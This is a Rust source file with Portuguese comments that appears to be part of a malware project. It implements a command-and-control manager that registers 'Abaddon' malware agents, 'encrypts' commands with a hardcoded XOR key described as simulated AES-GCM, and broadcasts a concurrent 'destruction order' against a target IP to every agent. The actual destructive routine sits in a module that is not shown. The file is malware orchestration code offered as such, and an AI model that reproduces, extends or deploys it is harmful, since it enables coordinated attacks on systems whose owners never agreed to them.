// Caminho: imperio-pro/rust-crates/imperio-core/src/agents/c2_manager.rs

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use crate::agents::abaddon_agent::{AbaddonMalwareAgent, MaliciousPayload};

#[derive(Debug, Clone)]
pub struct EncryptedPacket {
    pub ciphertext: Vec<u8>,
    pub nonce: [u8; 12],
}

pub struct CentralCommandControl {
    pub server_id: String,
    // Arc + Mutex permite gerenciar os agentes de forma segura entre múltiplas threads/tasks do Tokio
    pub active_agents: Arc<Mutex<HashMap<String, AbaddonMalwareAgent>>>,
    encryption_key: [u8; 32],
}

impl CentralCommandControl {
    /// Inicializa o Servidor C2 Central com uma chave secreta de criptografia
    pub fn new(server_id: &str) -> Self {
        Self {
            server_id: server_id.to_string(),
            active_agents: Arc::new(Mutex::new(HashMap::new())),
            encryption_key: [7u8; 32], // Chave simétrica simulada de 256 bits
        }
    }

    /// Registra um novo agente Abaddon sob o controle do C2
    pub fn register_agent(&self, agent: AbaddonMalwareAgent) {
        let mut agents = self.active_agents.lock().unwrap();
        agents.insert(agent.agent_id.clone(), agent);
    }

    /// Simula a criptografia AES-GCM de um comando enviado pelo C2 para o agente
    pub fn encrypt_command(&self, command: &str) -> EncryptedPacket {
        let nonce = [0u8; 12]; // Nonce estático apenas para fins de simulação
        // Criptografia XOR simulada usando a chave secreta
        let ciphertext: Vec<u8> = command
            .as_bytes()
            .iter()
            .enumerate()
            .map(|(i, byte)| byte ^ self.encryption_key[i % 32])
            .collect();

        EncryptedPacket { ciphertext, nonce }
    }

    /// Simula a descriptografia de uma resposta criptografada enviada pelo agente
    pub fn decrypt_response(&self, packet: EncryptedPacket) -> String {
        let decrypted_bytes: Vec<u8> = packet
            .ciphertext
            .iter()
            .enumerate()
            .map(|(i, byte)| byte ^ self.encryption_key[i % 32])
            .collect();

        String::from_utf8_lossy(&decrypted_bytes).into_owned()
    }

    /// Dispara uma ordem de ataque em paralelo para todos os agentes registrados
    pub async fn broadcast_destruction_order(&self, target_ip: &str) -> Vec<Result<String, String>> {
        let mut agents = self.active_agents.lock().unwrap();
        let mut tasks = Vec::new();

        // Movemos os agentes temporariamente para executar as funções assíncronas em paralelo
        for (id, agent) in agents.drain() {
            let ip = target_ip.to_string();
            let mut agent_worker = agent;

            // Criamos uma tarefa assíncrona concorrente para cada agente do ecossistema
            let handle = tokio::spawn(async move {
                let result = agent_worker.execute_destruction(&ip).await;
                (id, agent_worker, result)
            });
            tasks.push(handle);
        }

        let mut results = Vec::new();
        
        // Aguarda a finalização de todos os ataques concorrentes e reintroduz os agentes no C2
        for task in tasks {
            if let Ok((id, updated_agent, run_result)) = task.await {
                results.push(run_result);
                // Devolve o agente atualizado (com contagem de hosts e logs modificados) ao servidor
                agents.insert(id, updated_agent);
            }
        }

        results
    }
  }
              
